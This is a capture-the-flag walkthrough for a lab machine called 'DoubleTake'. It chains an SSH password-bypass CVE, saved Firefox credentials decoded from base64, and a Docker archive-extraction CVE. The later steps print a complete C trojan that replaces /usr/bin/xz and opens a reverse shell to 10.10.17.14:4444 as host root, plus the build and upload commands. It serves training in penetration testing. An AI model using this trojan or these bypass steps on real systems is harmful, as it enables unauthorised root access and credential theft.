# DoubleTake

#### **About**

`DoubleTake` is an easy-difficulty Linux machine running an AI agent platform behind a Docker container. Port 22 serves SSH from an Alpine container with OpenSSH 10.6p1 compiled against musl. CVE-2026-123158 bypasses password authentication for the `alpine` user by sending a 300-byte password that causes musl's `crypt()` to return `"*"`, matching the locked account's shadow entry. Inside the container, a saved `Firefox` login reveals credentials for the web application on port 80. The platform exposes a deploy endpoint that forwards archives to the Docker API's `PUT /containers/{id}/archive`. Docker 29.5.0 is vulnerable to CVE-2026-41567, which resolves decompression binaries from the container's overlay filesystem instead of the host's. Replacing `/usr/bin/xz` in the container and uploading a compressed archive through the deploy page causes the Docker daemon to execute the trojanized binary as host root.

Step 1 NMAP

```python
nmap -A <target IP>
```

![VirtualBox_Parrot HTB_29_11_2026_11_06_06.png](DoubleTake/dc8af3c3-1268-44fc-8cd9-0985ea9ede17.png)

We can see that a web server is running, so we can investigate it.

![VirtualBox_Parrot HTB_29_11_2026_11_08_25.png](DoubleTake/VirtualBox_Parrot_HTB_29_11_2026_11_08_25.png)

The server requires us to log in, but we don't have the credentials, so I'm going to look for another clue.

![VirtualBox_Parrot HTB_29_11_2026_11_18_26.png](DoubleTake/08ee2b02-11d9-4650-8ed8-6b8e1d8e63bc.png)

When we check the SSH version, we find that it is affected by CVE-2026-123158, also known as SSHOLE. We can now look for a PoC to reproduce the issue. [CVE-2026-123158](https://github.com/D1se0/CVE-2026-123158/blob/main/exploit.py) 

![VirtualBox_Parrot HTB_29_11_2026_11_18_26.png](DoubleTake/1d153322-fd19-4dfc-9f18-76ff99fda13f.png)

```bash
python3 <filename> -u alpine
```

We can now log in to SSH as alpine. We need to try logging in twice: first with the normal password, then with a password between 257 and 1,024 bytes long.

```python
python3
print ("a" * 300)
```

```bash
ssh alpine@<targetIP>
type normal password 
paste a*300
```

![VirtualBox_Parrot HTB_29_11_2026_11_56_26.png](DoubleTake/be3cd4c4-1db1-4d85-bedc-65b18f1e493a.png)

```bash
ls -la
cd .mozilla
ls
cd firefox
ls
cd zentara.default
ls
cat * | grep "passw" *
```

![VirtualBox_Parrot HTB_29_11_2026_12_01_57.png](DoubleTake/f48d44b9-4f4c-4c6d-9f68-49319a098d8c.png)

We find the username and password, but they seem to be encoded in Base64.

```bash
echo "<>" | base64 -d
```

![VirtualBox_Parrot HTB_29_11_2026_12_08_15.png](DoubleTake/4ff52254-dd17-4659-ae22-5514c1980213.png)

Now that we have the credentials, let's log in to the web server.

![VirtualBox_Parrot HTB_29_11_2026_12_10_21.png](DoubleTake/ca6f3ac0-c5de-45e5-a3b0-e0f917113252.png)

![VirtualBox_Parrot HTB_29_11_2026_12_10_36.png](DoubleTake/2f251be3-6a18-4737-98c8-2d874fe427d1.png)

we can investigate it 

![VirtualBox_Parrot HTB_29_11_2026_12_16_41.png](DoubleTake/c53371e5-9123-40ee-9633-f91678d8a7a9.png)

![VirtualBox_Parrot HTB_29_11_2026_12_19_44.png](DoubleTake/68bdb750-6596-4cdc-a186-bfb239d16630.png)

![VirtualBox_Parrot HTB_29_11_2026_12_22_06.png](DoubleTake/a3f5c4d2-37ca-40d6-ab63-4fe67ea143ba.png)

CVE-2026-41567

CVE-2026-41567 is a Docker vulnerability in which archive extraction can use a decompression binary from a container’s filesystem rather than the host’s trusted binary. Under certain conditions, this may allow code to run with host-level privileges.

 privilege-escalation

We know zentara deploy just can upload tar,  tar.xz  and tar.gz

![VirtualBox_Parrot HTB_29_11_2026_12_22_06.png](DoubleTake/VirtualBox_Parrot_HTB_29_11_2026_12_22_06.png)

So we can uploads a trojan by c language

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/10.10.17.14/4444 0>&1", NULL);
    return 1;
}
```

```bash
sudo nano xz.c #copy c script above
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin && cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd .. &&rm -rf pkg

```

after this we can upload to zentara

![VirtualBox_Parrot HTB_29_11_2026_12_47_06.png](DoubleTake/d78fb209-7d74-49f5-8b31-f75f33591efd.png)

we need change target path to / since represent the real /usr/bin/xz. The next step we should be tar.xz to trigger malicious /usr/bin/xz  

```bash
echo "<what you want" > t && tar cf - t | xz > <what you want>.tar.xz && rm t
```

Meanwhile, set a listener  

```bash
nc -lvnp 4444 #same with the c script and dont forget change tunip to your own 
```

![VirtualBox_Parrot HTB_29_11_2026_13_01_27.png](DoubleTake/VirtualBox_Parrot_HTB_29_11_2026_13_01_27.png)

You can now retrieve all the flags.